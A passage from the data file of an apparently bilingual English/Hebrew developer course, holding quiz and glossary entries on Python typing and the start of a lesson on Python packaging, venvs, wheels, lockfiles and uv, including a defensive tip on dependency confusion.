      a: { en: "Two different jobs. Hints plus a checker (mypy/pyright in CI and the editor) prove internal consistency before deploy: no None where a value is required, correct call signatures, exhaustive matches, safe refactors across 100k lines. They cost nothing at runtime. Untrusted input needs runtime parsing at each boundary: pydantic (or msgspec) models with extra='forbid', constraints (ge/le, patterns, Literal), and model_validate_json at the HTTP handler, the queue consumer, the config loader. Parse once into a typed, frozen object; inside, functions accept that type, so the checker guarantees raw dicts never leak inward.", he: "שני תפקידים שונים. hints יחד עם checker (mypy/pyright ב-CI ובעורך) מוכיחים עקביות פנימית לפני ה-deploy: אין None במקום שחייב ערך, חתימות קריאה נכונות, match שמכסה הכל, refactors בטוחים על 100k שורות. אין להם עלות בזמן ריצה. קלט לא אמין צריך פענוח בזמן ריצה בכל גבול: models של pydantic (או msgspec) עם extra='forbid', אילוצים (ge/le, patterns, Literal), ו-model_validate_json ב-handler של ה-HTTP, ב-consumer של התור, ב-loader של ה-config. מפענחים פעם אחת לאובייקט frozen עם טיפוס; בפנים הפונקציות מקבלות את הטיפוס הזה, וה-checker מבטיח שאף dict גולמי לא דולף פנימה." }
    },
    {
      q: { en: "When would you choose a Protocol over an abstract base class?", he: "מתי תבחר ב-Protocol ולא ב-abstract base class?" },
      a: { en: "Protocol when I only care about shape and don't own the implementations: a third-party client, a file-like object, a test fake. Implementations don't need to import or inherit anything, which keeps dependencies pointing the right way (the core defines the Protocol, adapters satisfy it). ABC when I want shared code in the base, a registry of subclasses, or a runtime guarantee that abstract methods are implemented (instantiation fails). runtime_checkable Protocols only check method names at isinstance time, not signatures, so don't rely on them for validation.", he: "Protocol כשאכפת לי רק מהצורה והמימושים לא שלי: client של צד שלישי, אובייקט שמתנהג כמו קובץ, fake לבדיקות. המימושים לא צריכים לייבא או לרשת כלום, וזה שומר על כיוון התלויות הנכון (הליבה מגדירה את ה-Protocol, וה-adapters עומדים בו). ABC כשאני רוצה קוד משותף בבסיס, רישום של תת-מחלקות, או הבטחה בזמן ריצה שהמתודות האבסטרקטיות ממומשות (היצירה נכשלת). Protocols עם runtime_checkable בודקים ב-isinstance רק שמות של מתודות, לא חתימות, אז אל תסמוך עליהם ל-validation." }
    }
  ],
  quiz: [
    {
      q: { en: "What happens at runtime when you call <code>def f(n: int)</code> with <code>f(\"3\")</code> and no checker runs?", he: "מה קורה בזמן ריצה כשקוראים ל-def f(n: int) עם f(\"3\") ושום checker לא רץ?" },
      options: [ { en: "TypeError is raised", he: "נזרק TypeError" }, { en: "The string is passed through unchanged", he: "המחרוזת עוברת כמו שהיא" }, { en: "Python converts it to 3", he: "Python ממיר אותה ל-3" }, { en: "A warning is printed", he: "מודפסת אזהרה" } ],
      answer: 1,
      explain: { en: "The interpreter only stores annotations; enforcement comes from static checkers or runtime parsers like pydantic.", he: "ה-interpreter רק שומר את ה-annotations; אכיפה מגיעה מ-checkers סטטיים או מ-parsers בזמן ריצה כמו pydantic." }
    },
    {
      q: { en: "Which tool fits best for validating an incoming JSON request body?", he: "איזה כלי הכי מתאים ל-validation של גוף בקשה בפורמט JSON?" },
      options: [ { en: "TypedDict", he: "TypedDict" }, { en: "@dataclass", he: "@dataclass" }, { en: "A pydantic BaseModel with model_validate_json", he: "BaseModel של pydantic עם model_validate_json" }, { en: "typing.cast", he: "typing.cast" } ],
      answer: 2,
      explain: { en: "TypedDict, dataclass and cast perform no runtime checks. Pydantic parses, coerces or rejects, and reports field-level errors.", he: "TypedDict, dataclass ו-cast לא בודקים כלום בזמן ריצה. pydantic מפענח, ממיר או דוחה, ומדווח שגיאות ברמת השדה." }
    },
    {
      q: { en: "A class has put() and get() matching the BlobStore Protocol but doesn't inherit from it. Does mypy accept it where BlobStore is expected?", he: "למחלקה יש put() ו-get() שתואמים ל-Protocol בשם BlobStore, אבל היא לא יורשת ממנו. האם mypy יקבל אותה במקום שמצפה ל-BlobStore?" },
      options: [ { en: "No, it must inherit", he: "לא, היא חייבת לרשת" }, { en: "Yes: Protocols are structural", he: "כן: Protocols הם מבניים (structural)" }, { en: "Only with @runtime_checkable", he: "רק עם @runtime_checkable" }, { en: "Only if registered with BlobStore.register()", he: "רק אם נרשמה עם BlobStore.register()" } ],
      answer: 1,
      explain: { en: "Structural typing: matching method signatures are enough. register() is an ABC feature; runtime_checkable only affects isinstance.", he: "structural typing: מספיק שהחתימות של המתודות תואמות. register() הוא יכולת של ABC; runtime_checkable משפיע רק על isinstance." }
    }
  ],
  related: ["pr-input-validation", "py-data-model", "py-packaging-envs", "python-infra-toolbox", "python-web-frameworks", "pr-unit-testing-craft", "pr-time-timestamps"]
});

INFRA.glossary.push({ term: "Type hint", track: "python", def: { en: "A Python annotation (def f(n: int) -> str) read by static checkers like mypy and pyright; the interpreter does not enforce it at runtime.", he: "annotation ב-Python (def f(n: int) -> str) ש-checkers סטטיים כמו mypy ו-pyright קוראים; ה-interpreter לא אוכף אותו בזמן ריצה." }, lesson: "py-typing-validation", aliases: ["type hints", "type annotations"] });
INFRA.glossary.push({ term: "mypy", track: "python", def: { en: "The reference static type checker for Python; runs in CI and the editor to catch type errors before runtime.", he: "ה-type checker הסטטי המקורי של Python; רץ ב-CI ובעורך ותופס שגיאות טיפוסים לפני זמן ריצה." }, lesson: "py-typing-validation", aliases: ["pyright"] });
INFRA.glossary.push({ term: "typing.Protocol", track: "python", def: { en: "Structural typing (PEP 544): any class with matching methods satisfies the Protocol, no inheritance needed. Static duck typing.", he: "structural typing (PEP 544): כל מחלקה עם מתודות תואמות עומדת ב-Protocol, בלי ירושה. duck typing סטטי." }, lesson: "py-typing-validation", aliases: ["structural typing"] });
INFRA.glossary.push({ term: "Pydantic", track: "python", def: { en: "A Python library (v2 core in Rust) that parses and validates untrusted data into typed models, with JSON in/out and JSON Schema.", he: "ספריית Python (הליבה של v2 כתובה ב-Rust) שמפענחת ובודקת מידע לא אמין לתוך models עם טיפוסים, כולל JSON פנימה והחוצה ו-JSON Schema." }, lesson: "py-typing-validation", aliases: ["pydantic v2", "BaseModel"] });
INFRA.glossary.push({ term: "dataclass", track: "python", def: { en: "A stdlib decorator that generates __init__, __repr__ and __eq__ for record classes; options frozen, slots, kw_only. No runtime validation.", he: "decorator מהספרייה הסטנדרטית שמייצר __init__, __repr__ ו-__eq__ למחלקות רשומה; אפשרויות frozen, slots, kw_only. בלי validation בזמן ריצה." }, lesson: "py-typing-validation", aliases: ["dataclasses"] });

INFRA.lessons.push({
  id: "py-packaging-envs",
  track: "python",
  order: 4,
  icon: "📦",
  level: 2,
  minutes: 19,
  title: { en: "Python Packaging and Environments: venv, pyproject, Wheels, Lockfiles, uv and Docker", he: "אריזה וסביבות ב-Python: venv, pyproject, wheels, lockfiles, uv ו-Docker" },
  tldr: {
    en: "'Works on my machine' in Python is almost always a different interpreter, a different site-packages, or a different version of a transitive dependency. Isolate with a venv, declare in pyproject.toml, resolve once into a lockfile (uv.lock), install exactly that lock everywhere (uv sync --frozen), and build Docker images from the lock on a glibc base so wheels install instead of compiling.",
    he: "'אצלי זה עובד' ב-Python הוא כמעט תמיד interpreter אחר, site-packages אחר, או גרסה אחרת של תלות טרנזיטיבית. מבודדים עם venv, מצהירים ב-pyproject.toml, פותרים פעם אחת ל-lockfile (uv.lock), מתקינים בדיוק את ה-lock הזה בכל מקום (uv sync --frozen), ובונים images של Docker מה-lock על בסיס glibc כדי ש-wheels יותקנו במקום להתקמפל."
  },
  intro: {
    en: `<p>It's a quiet Tuesday. You fix one typo in a Flask service, the pipeline builds a new image, and the new Pods crash: <code>ImportError: cannot import name 'url_quote' from 'werkzeug.urls'</code>. You never touched Werkzeug. You check out last week's commit, build that, and it crashes in the same way. On your laptop everything works.</p>
<p>The code is the same, so the difference is in what was installed around it. This lesson follows an <code>import</code> from the interpreter to the package file, and then shows how to install the same set of packages everywhere. By the end you'll be able to explain this crash, roll it back safely, and build an image where it can't happen.</p>`,
    he: `<p>יום שלישי שקט. אתה מתקן שגיאת כתיב אחת בשירות Flask, ה-pipeline בונה image חדש, וה-Pods החדשים קורסים: <code>ImportError: cannot import name 'url_quote' from 'werkzeug.urls'</code>. לא נגעת ב-Werkzeug. אתה חוזר ל-commit מהשבוע שעבר, בונה אותו, והוא קורס בדיוק אותו דבר. בלפטופ שלך הכל עובד.</p>
<p>הקוד זהה, אז ההבדל הוא במה שהותקן סביבו. השיעור עוקב אחרי <code>import</code> מה-interpreter ועד קובץ החבילה, ואז מראה איך להתקין את אותו סט חבילות בכל מקום. בסוף תדע להסביר את הקריסה הזאת, לחזור ממנה אחורה בבטחה, ולבנות image שבו היא לא יכולה לקרות.</p>`
  },
  analogy: {
    en: "pyproject.toml is a recipe that says 'flour, about 1 kg, any brand'. The lockfile is the receipt from the exact shopping trip: brand, batch number, weight, checksum. Two bakers following the recipe on different days get different bread; two bakers using the receipt get the same bread. A wheel is a pre-baked loaf you just unwrap; an sdist is the raw ingredients, and baking them needs an oven (a compiler) that your slim kitchen might not have.",
    he: "pyproject.toml הוא מתכון שאומר 'קמח, בערך קילו, כל מותג'. ה-lockfile הוא הקבלה מהקנייה המדויקת: מותג, מספר אצווה, משקל, checksum. שני אופים שעובדים לפי המתכון בימים שונים יקבלו לחם שונה; שני אופים שעובדים לפי הקבלה יקבלו את אותו לחם. wheel הוא כיכר אפויה שרק פותחים מהעטיפה; sdist הוא חומרי הגלם, ולאפות אותם צריך תנור (קומפיילר) שאולי אין במטבח ה-slim שלך."
  },
  sections: [
    {
      h: { en: "Where does an import come from?", he: "מאיפה מגיע import?" },
      body: {
        en: `<p>When you write <code>import requests</code>, Python searches the directories in <code>sys.path</code> in order: the script's directory, <code>PYTHONPATH</code>, the standard library, and then <strong>site-packages</strong>, where installed packages live. There are usually several site-packages on one machine, and the one you get depends on <em>which python binary you ran</em>.</p>
<p>That explains the oldest complaint in Python, "pip installed it but the import fails". The <code>pip</code> you ran belongs to a different interpreter than the <code>python</code> you ran. Two commands show who you are:</p>
<pre>$ python -c "import sys; print(sys.executable); print(sys.prefix, sys.base_prefix)"
/home/dev/svc/.venv/bin/python
/home/dev/svc/.venv /usr/local          # prefix != base_prefix  -&gt; inside a venv

$ python -m pip --version               # ALWAYS python -m pip, never bare pip
pip 25.2 from /home/dev/svc/.venv/lib/python3.12/site-packages/pip (python 3.12)</pre>
<p><code>sys.prefix</code> differs from <code>sys.base_prefix</code>, so this Python runs inside a virtual environment. And <code>python -m pip</code> always uses the pip of that same Python, so there's nothing to mix up.</p>
<p>A virtual environment, or <strong>venv</strong>, is only a directory. It holds <code>pyvenv.cfg</code>, which points at the base interpreter, a <code>bin/python</code> symlink to it, and an empty <code>lib/python3.12/site-packages</code> of its own. "Activating" just puts <code>.venv/bin</code> at the start of <code>PATH</code>, and running <code>.venv/bin/python</code> directly does the same. Because the venv is tied to an absolute path and to one interpreter, you can't copy it to another machine or to another minor version.</p>
<p>Two rules save a lot of trouble here:</p>
<ul>
<li>Never run <code>sudo pip install</code> into the system Python. Debian and Ubuntu now block it (PEP 668, <code>error: externally-managed-environment</code>).</li>
<li>Pin the interpreter too, with <code>requires-python</code> and <code>.python-version</code>. Minor versions aren't binary compatible: a package built for <code>cp312</code> won't load on 3.13.</li>
</ul>
<p>What is that <code>cp312</code>, and who built the package for it?</p>`,
        he: `<p>כשאתה כותב <code>import requests</code>, החיפוש עובר על התיקיות שב-<code>sys.path</code> לפי הסדר: התיקייה של הסקריפט, <code>PYTHONPATH</code>, הספרייה הסטנדרטית, ואז <strong>site-packages</strong>, שם נמצאות החבילות המותקנות. במכונה אחת יש בדרך כלל כמה site-packages, ומה שתקבל תלוי <em>באיזה קובץ python הרצת</em>.</p>
<p>זה מסביר את התלונה הוותיקה ביותר ב-Python, "pip התקין אבל ה-import נכשל". ה-<code>pip</code> שהרצת שייך ל-interpreter אחר מה-<code>python</code> שהרצת. שתי פקודות מראות איפה אתה:</p>
<pre>$ python -c "import sys; print(sys.executable); print(sys.prefix, sys.base_prefix)"
/home/dev/svc/.venv/bin/python
/home/dev/svc/.venv /usr/local          # prefix != base_prefix  -&gt; inside a venv

$ python -m pip --version               # ALWAYS python -m pip, never bare pip
pip 25.2 from /home/dev/svc/.venv/lib/python3.12/site-packages/pip (python 3.12)</pre>
<p>הערך של <code>sys.prefix</code> שונה מ-<code>sys.base_prefix</code>, ולכן ה-Python הזה רץ בתוך סביבה וירטואלית. ו-<code>python -m pip</code> תמיד משתמש ב-pip של אותו Python, כך שאין מה לבלבל.</p>
<p>סביבה וירטואלית, או <strong>venv</strong>, היא רק תיקייה. יש בה <code>pyvenv.cfg</code> שמצביע על ה-interpreter הבסיסי, <code>bin/python</code> שהוא symlink אליו, ו-<code>lib/python3.12/site-packages</code> ריק משלה. "הפעלה" רק שמה את <code>.venv/bin</code> בתחילת ה-<code>PATH</code>, והרצה ישירה של <code>.venv/bin/python</code> עושה את אותו דבר. ה-venv קשור לנתיב מוחלט ול-interpreter אחד, ולכן אי אפשר להעתיק אותו למכונה אחרת או לגרסת minor אחרת.</p>
<p>שני כללים חוסכים כאן הרבה צרות:</p>
<ul>
<li>אף פעם אל תריץ <code>sudo pip install</code> לתוך ה-Python של המערכת. Debian ו-Ubuntu כבר חוסמים את זה (PEP 668, <code>error: externally-managed-environment</code>).</li>
<li>נעל גם את ה-interpreter, עם <code>requires-python</code> ו-<code>.python-version</code>. גרסאות minor לא תואמות ברמה הבינארית: חבילה שנבנתה ל-<code>cp312</code> לא תיטען ב-3.13.</li>
</ul>
<p>מה זה ה-<code>cp312</code> הזה, ומי בנה בשבילו את החבילה?</p>`
      }
    },
    {
      h: { en: "From pyproject.toml to a wheel that fits your machine", he: "מ-pyproject.toml ועד wheel שמתאים למכונה שלך" },
      body: {
        en: `<p>A project describes itself in <code>pyproject.toml</code>. In this one, look at three parts: the dependencies with their version ranges, the dev tools that aren't shipped, and the build system at the bottom:</p>
<pre># pyproject.toml (PEP 621 metadata + PEP 517 build backend)
[project]
name = "deployer"
version = "1.4.0"
requires-python = "&gt;=3.12"
dependencies = [
  "httpx&gt;=0.27,&lt;1",          # ranges here: this is a library-style declaration
  "pydantic&gt;=2.7,&lt;3",
  "boto3&gt;=1.35",
]
[project.optional-dependencies]
k8s = ["kubernetes&gt;=30"]
[project.scripts]
deployer = "deployer.cli:app"   # creates a 'deployer' command on install

[dependency-groups]              # PEP 735: dev tools, not shipped
dev = ["pytest&gt;=8", "mypy&gt;=1.11", "ruff"]

[build-system]
requires = ["hatchling"]         # or setuptools, flit-core, pdm-backend, uv_build
build-backend = "hatchling.build"</pre>
<p>The <strong>build backend</strong> turns the source into a file that others can install. There are two kinds:</p>
<ul>
<li>An <strong>sdist</strong> (<code>.tar.gz</code>) is the source. Installing it runs the build on your machine, and for C or Rust extensions that takes compilers, headers and minutes of CPU.</li>
<li>A <strong>wheel</strong> (<code>.whl</code>) is a zip that was already built. Installing it is unzip and copy.</li>
</ul>
<p>A built file fits only some machines, and its name says which. Read the tags in the first name, then compare it with the second:</p>
<pre>numpy-2.1.3-cp312-cp312-manylinux_2_17_x86_64.manylinux2014_x86_64.whl
      │     │     │     └─ platform: needs glibc &gt;= 2.17, x86_64
      │     │     └─ ABI: CPython 3.12
      │     └─ Python tag: CPython 3.12
      └─ version
requests-2.32.3-py3-none-any.whl     # pure Python: any OS, any arch</pre>
<p>The second wheel is pure Python and runs anywhere. The first is tied to CPython 3.12 and to a C library. <strong>manylinux</strong> wheels (PEP 600) are for <em>glibc</em> distributions: Debian, Ubuntu, RHEL, Amazon Linux. <strong>Alpine uses musl libc</strong>, so it needs <strong>musllinux</strong> wheels (PEP 656). Many popular packages publish them now, but not all, and not for every version or architecture.</p>
<p>When pip can't find a wheel that fits, it quietly takes the sdist and compiles it. An Alpine build of a data-science image can go from 40 seconds to 25 minutes, need <code>gcc musl-dev gfortran openblas-dev</code>, and end up <em>larger</em> than the slim image. musl's memory allocator and DNS resolver also behave differently under load.</p>
<blockquote>⚠️ Production tip: add <code>--only-binary=:all:</code> (pip) or <code>UV_NO_BUILD=1</code> / <code>--no-build</code> (uv) in CI so a missing wheel fails the build loudly instead of turning into a 25-minute compile with a different compiler than upstream used.</blockquote>
<p>Now you know what gets installed. The <code>dependencies</code> list says <code>httpx&gt;=0.27,&lt;1</code>, though, and that leaves open <em>which</em> version. Who decides?</p>`,
        he: `<p>פרויקט מתאר את עצמו ב-<code>pyproject.toml</code>. בקובץ הזה הסתכל על שלושה חלקים: התלויות עם טווחי הגרסאות, כלי ה-dev שלא נשלחים עם המוצר, וה-build system שבתחתית:</p>
<pre># pyproject.toml (PEP 621 metadata + PEP 517 build backend)
[project]
name = "deployer"
version = "1.4.0"
requires-python = "&gt;=3.12"
dependencies = [
  "httpx&gt;=0.27,&lt;1",          # ranges here: this is a library-style declaration
  "pydantic&gt;=2.7,&lt;3",
  "boto3&gt;=1.35",
]
[project.optional-dependencies]
k8s = ["kubernetes&gt;=30"]
[project.scripts]
deployer = "deployer.cli:app"   # creates a 'deployer' command on install

[dependency-groups]              # PEP 735: dev tools, not shipped
dev = ["pytest&gt;=8", "mypy&gt;=1.11", "ruff"]

[build-system]
requires = ["hatchling"]         # or setuptools, flit-core, pdm-backend, uv_build
build-backend = "hatchling.build"</pre>
<p>ה-<strong>build backend</strong> הופך את קוד המקור לקובץ שאחרים יכולים להתקין. יש שני סוגים:</p>
<ul>
<li><strong>sdist</strong> (<code>.tar.gz</code>) הוא קוד המקור. ההתקנה שלו מריצה את ה-build אצלך, ובהרחבות של C או Rust זה דורש קומפיילרים, headers ודקות של CPU.</li>
<li><strong>wheel</strong> (<code>.whl</code>) הוא zip שכבר נבנה. ההתקנה שלו היא פתיחה והעתקה.</li>
</ul>
<p>קובץ בנוי מתאים רק לחלק מהמכונות, והשם שלו אומר לאילו. קרא את התגיות בשם הראשון, והשווה אותו לשני:</p>
<pre>numpy-2.1.3-cp312-cp312-manylinux_2_17_x86_64.manylinux2014_x86_64.whl
      │     │     │     └─ platform: needs glibc &gt;= 2.17, x86_64
      │     │     └─ ABI: CPython 3.12
      │     └─ Python tag: CPython 3.12
      └─ version
requests-2.32.3-py3-none-any.whl     # pure Python: any OS, any arch</pre>
<p>ה-wheel השני הוא Python טהור ורץ בכל מקום. הראשון קשור ל-CPython 3.12 ולספריית C מסוימת. wheels מסוג <strong>manylinux</strong> (PEP 600) מיועדים להפצות של <em>glibc</em>: Debian, Ubuntu, RHEL וגם Amazon Linux. <strong>Alpine משתמש ב-musl libc</strong>, ולכן הוא צריך wheels מסוג <strong>musllinux</strong> (PEP 656). הרבה חבילות פופולריות כבר מפרסמות אותם, אבל לא כולן, ולא לכל גרסה או ארכיטקטורה.</p>
<p>כש-pip לא מוצא wheel מתאים, הוא לוקח בשקט את ה-sdist ומקמפל אותו. build של image ל-data science על Alpine יכול לקפוץ מ-40 שניות ל-25 דקות, לדרוש <code>gcc musl-dev gfortran openblas-dev</code>, ולצאת <em>גדול יותר</em> מה-image ה-slim. גם ה-allocator וה-DNS resolver של musl מתנהגים אחרת תחת עומס.</p>
<blockquote>⚠️ טיפ לפרודקשן: הוסף ב-CI את <code>--only-binary=:all:</code> (pip) או <code>UV_NO_BUILD=1</code> / <code>--no-build</code> (uv), כדי ש-wheel חסר יכשיל את ה-build ברעש, במקום להפוך לקומפילציה של 25 דקות עם קומפיילר אחר מזה שה-upstream השתמש בו.</blockquote>
<p>עכשיו אתה יודע מה מותקן. אבל ברשימת ה-<code>dependencies</code> כתוב <code>httpx&gt;=0.27,&lt;1</code>, וזה משאיר פתוח <em>איזו</em> גרסה. מי מחליט?</p>`
      }
    },
    {
      h: { en: "Lockfiles: the list that was really installed", he: "Lockfiles: הרשימה של מה שבאמת הותקן" },
      body: {
        en: `<p>Without a lockfile, the date decides. <code>pyproject.toml</code> lists only your <em>direct</em> dependencies. A real service has 5-10x more <em>transitive</em> ones, the dependencies of your dependencies, and any of them can release a new version tomorrow. This is what happened to us on that Tuesday:</p>
<pre># the anti-pattern that pages people
requirements.txt:
  flask==2.2.5          # pinned
                        # but Werkzeug (Flask's dependency) is NOT pinned:
                        # Flask 2.2 declares Werkzeug&gt;=2.2.2, no upper bound
# rebuild after Werkzeug 3.0 shipped:
ImportError: cannot import name 'url_quote' from 'werkzeug.urls'</pre>
<p>Flask was pinned, and Werkzeug wasn't. The build took the newest Werkzeug of that day, 3.0, which had removed the function that Flask 2.2 imports. The old commit had the same open range, so building it again gave the same broken set. The laptop worked because its venv was created before the release.</p>
<p>A <strong>lockfile</strong> closes the gap. It records the whole resolved graph: every package, its exact version, and the sha256 of every file. CI, the Docker build and your laptop then install identical sets, and a file that was tampered with fails the hash check. Several tools write one:</p>
<table>
<tr><th>Tool</th><th>Lock</th><th>Notes</th></tr>
<tr><td>uv</td><td><code>uv.lock</code></td><td>Universal: one lock resolves for all platforms and Python versions in <code>requires-python</code>. Very fast (Rust).</td></tr>
<tr><td>pip-tools</td><td><code>requirements.txt</code> from <code>pip-compile --generate-hashes</code></td><td>Simple and battle-tested; one lock per platform/Python.</td></tr>
<tr><td>Poetry</td><td><code>poetry.lock</code></td><td>Popular in apps; slower resolver; Poetry 2 supports PEP 621 <code>[project]</code>.</td></tr>
<tr><td>Standard</td><td><code>pylock.toml</code> (PEP 751, accepted 2025)</td><td>Tool-neutral format; <code>uv export --format pylock.toml</code> writes it, and pip can install from it (<code>pip install -r pylock.toml</code>, still experimental).</td></tr>
</table>
<p>Should every project commit a lock? <strong>Applications and services</strong> should, and they deploy exactly what it says. <strong>Libraries</strong> declare ranges and don't ship a lock, because they have to live next to other packages.</p>
<p>With a lock, an update becomes a decision: a PR from Renovate/Dependabot, or <code>uv lock --upgrade-package httpx</code>, that runs all the tests. It's no longer a side effect of building an image. Let's see that in daily work.</p>`,
        he: `<p>בלי lockfile, התאריך מחליט. ב-<code>pyproject.toml</code> מופיעות רק התלויות ה-<em>ישירות</em> שלך. לשירות אמיתי יש פי 5-10 יותר תלויות <em>טרנזיטיביות</em>, התלויות של התלויות, וכל אחת מהן יכולה לשחרר גרסה חדשה מחר. זה מה שקרה לנו באותו יום שלישי:</p>
<pre># the anti-pattern that pages people
requirements.txt:
  flask==2.2.5          # pinned
                        # but Werkzeug (Flask's dependency) is NOT pinned:
                        # Flask 2.2 declares Werkzeug&gt;=2.2.2, no upper bound
# rebuild after Werkzeug 3.0 shipped:
ImportError: cannot import name 'url_quote' from 'werkzeug.urls'</pre>
<p>הגרסה של Flask הייתה נעולה, ושל Werkzeug לא. ה-build לקח את ה-Werkzeug החדש ביותר באותו יום, 3.0, שהסיר את הפונקציה ש-Flask 2.2 מייבא. ל-commit הישן היה אותו טווח פתוח, ולכן build חדש שלו נתן את אותו סט שבור. הלפטופ עבד כי ה-venv שלו נוצר לפני השחרור.</p>
<p><strong>lockfile</strong> סוגר את הפער. הוא מתעד את כל הגרף אחרי הפתרון: כל חבילה, הגרסה המדויקת שלה, וה-sha256 של כל קובץ. ה-CI, ה-build של Docker והלפטופ שלך מתקינים אז סט זהה, וקובץ שמישהו שינה נכשל בבדיקת ה-hash. כמה כלים כותבים קובץ כזה:</p>
<table>
<tr><th>כלי</th><th>Lock</th><th>הערות</th></tr>
<tr><td>uv</td><td><code>uv.lock</code></td><td>אוניברסלי: lock אחד פותר לכל הפלטפורמות וגרסאות ה-Python שב-<code>requires-python</code>. מהיר מאוד (Rust).</td></tr>
<tr><td>pip-tools</td><td><code>requirements.txt</code> מתוך <code>pip-compile --generate-hashes</code></td><td>פשוט ומוכח; lock אחד לכל פלטפורמה וגרסת Python.</td></tr>
<tr><td>Poetry</td><td><code>poetry.lock</code></td><td>פופולרי באפליקציות; resolver איטי יותר; Poetry 2 תומך ב-<code>[project]</code> של PEP 621.</td></tr>
<tr><td>סטנדרט</td><td><code>pylock.toml</code> (PEP 751, התקבל ב-2025)</td><td>פורמט שלא תלוי בכלי; <code>uv export --format pylock.toml</code> כותב אותו, ו-pip יודע להתקין ממנו (<code>pip install -r pylock.toml</code>, עדיין ניסיוני).</td></tr>
</table>
<p>האם כל פרויקט צריך לעשות commit ל-lock? <strong>אפליקציות ושירותים</strong> כן, והם פורסים בדיוק את מה שכתוב בו. <strong>ספריות</strong> מצהירות על טווחים ולא מפיצות lock, כי הן צריכות לחיות ליד חבילות אחרות.</p>
<p>עם lock, עדכון הופך להחלטה: PR של Renovate או Dependabot, או <code>uv lock --upgrade-package httpx</code>, שמריץ את כל הבדיקות. הוא כבר לא תוצר לוואי של בניית image. כך עובדים איתו ביום-יום.</p>`
      }
    },
    {
      h: { en: "A day with uv, and packages from a private index", he: "יום עם uv, וחבילות מ-index פרטי" },
      body: {
        en: `<p><code>uv</code> covers the whole path in one tool: it installs Python, creates the venv, resolves, locks and runs. The first block is what you type while developing. The last two commands are for machines:</p>
<pre>$ uv python install 3.13          # managed CPython builds, no pyenv needed
$ uv init deployer &amp;&amp; cd deployer # pyproject.toml, .python-version, src layout
$ uv add httpx "pydantic&gt;=2.7"     # edits pyproject, resolves, updates uv.lock, syncs .venv
$ uv add --dev pytest mypy        # into [dependency-groups].dev
$ uv run pytest -q                # runs inside the project venv, syncing first if needed
$ uv lock --upgrade-package httpx # deliberate, reviewable upgrade
$ uv tree --depth 2               # who pulled in what
$ uvx ruff check .                # run a tool in a throwaway env (like pipx run)

# CI and Docker: install exactly the lock, never re-resolve
$ uv sync --locked                # error if uv.lock is out of date with pyproject.toml
$ uv sync --frozen --no-dev       # use uv.lock as-is, don't even check pyproject</pre>
<p>You never activated a venv or ran pip: <code>uv run</code> syncs the environment first and then runs your command in it. The two flags at the end look alike and do different jobs. <code>--locked</code> in CI fails when somebody edited <code>pyproject.toml</code> and forgot to commit the lock. <code>--frozen</code> is for the Docker build, after the lock was checked. With either one, nothing is resolved at deploy time.</p>
<p>Companies also have their own packages, in a <strong>private index</strong> such as Artifactory, Nexus, AWS CodeArtifact or the registries of GitLab and GitHub. This config says that one package may come from there and from nowhere else:</p>
<pre>[[tool.uv.index]]
name = "internal"
url = "https://pypi.internal.example/simple"
explicit = true                    # only used for packages pinned to it below

[tool.uv.sources]
acme-auth = { index = "internal" } # acme-auth can ONLY come from internal
# credentials via env: UV_INDEX_INTERNAL_USERNAME / UV_INDEX_INTERNAL_PASSWORD</pre>
<p>That limit is about security. If a tool looks for <code>acme-auth</code> in two places, someone else can publish it in the public one:</p>
<blockquote>⚠️ Production tip: <code>pip install --extra-index-url https://internal/...</code> is the classic <strong>dependency confusion</strong> hole: pip considers both indexes and picks the highest version, so an attacker who publishes <code>acme-auth==99.0</code> on public PyPI wins. Pin internal packages to the internal index (as above), or point <code>--index-url</code> at a proxy that mirrors PyPI and blocks public names that shadow internal ones. More in <a href="#/lesson/staff-supply-chain">software supply chain</a>.</blockquote>
<p>The lock is in place and the sources are safe. The last step is to put exactly this set into an image.</p>`,
        he: `<p><code>uv</code> מכסה את כל הדרך בכלי אחד: מתקין Python, יוצר את ה-venv, פותר תלויות, נועל ומריץ. הבלוק הראשון הוא מה שמקלידים בזמן פיתוח. שתי הפקודות האחרונות מיועדות למכונות:</p>
<pre>$ uv python install 3.13          # managed CPython builds, no pyenv needed
$ uv init deployer &amp;&amp; cd deployer # pyproject.toml, .python-version, src layout
$ uv add httpx "pydantic&gt;=2.7"     # edits pyproject, resolves, updates uv.lock, syncs .venv
$ uv add --dev pytest mypy        # into [dependency-groups].dev
$ uv run pytest -q                # runs inside the project venv, syncing first if needed
$ uv lock --upgrade-package httpx # deliberate, reviewable upgrade
$ uv tree --depth 2               # who pulled in what
$ uvx ruff check .                # run a tool in a throwaway env (like pipx run)

# CI and Docker: install exactly the lock, never re-resolve
$ uv sync --locked                # error if uv.lock is out of date with pyproject.toml
$ uv sync --frozen --no-dev       # use uv.lock as-is, don't even check pyproject</pre>
<p>לא הפעלת venv ולא הרצת pip: הפקודה <code>uv run</code> קודם מסנכרנת את הסביבה ואז מריצה בתוכה את הפקודה שלך. שני הדגלים שבסוף דומים, ועושים עבודות שונות. <code>--locked</code> ב-CI נכשל כשמישהו ערך את <code>pyproject.toml</code> ושכח לעשות commit ל-lock. <code>--frozen</code> מיועד ל-build של Docker, אחרי שה-lock כבר נבדק. עם כל אחד מהם, שום דבר לא נפתר מחדש בזמן ה-deploy.</p>
<p>לחברות יש גם חבילות משלהן, ב-<strong>index פרטי</strong> כמו Artifactory, Nexus, AWS CodeArtifact או ה-registries של GitLab ו-GitHub. ההגדרה הזאת אומרת שחבילה אחת יכולה להגיע משם, ומשום מקום אחר:</p>
<pre>[[tool.uv.index]]
name = "internal"
url = "https://pypi.internal.example/simple"
explicit = true                    # only used for packages pinned to it below

[tool.uv.sources]
acme-auth = { index = "internal" } # acme-auth can ONLY come from internal
# credentials via env: UV_INDEX_INTERNAL_USERNAME / UV_INDEX_INTERNAL_PASSWORD</pre>
<p>ההגבלה הזאת היא עניין של אבטחה. אם כלי מחפש את <code>acme-auth</code> בשני מקומות, מישהו אחר יכול לפרסם אותה במקום הציבורי:</p>
<blockquote>⚠️ טיפ לפרודקשן: <code>pip install --extra-index-url https://internal/...</code> הוא החור הקלאסי של <strong>dependency confusion</strong>: pip שוקל את שני ה-indexes ובוחר את הגרסה הגבוהה ביותר, אז תוקף שמפרסם <code>acme-auth==99.0</code> ב-PyPI הציבורי מנצח. נעל חבילות פנימיות ל-index הפנימי (כמו בדוגמה), או הפנה את <code>--index-url</code> ל-proxy שמשקף את PyPI וחוסם שמות ציבוריים שמתחזים לפנימיים. עוד בשיעור על <a href="#/lesson/staff-supply-chain">software supply chain</a>.</blockquote>
<p>ה-lock במקום והמקורות בטוחים. הצעד האחרון הוא להכניס בדיוק את הסט הזה ל-image.</p>`
      }
    },
    {
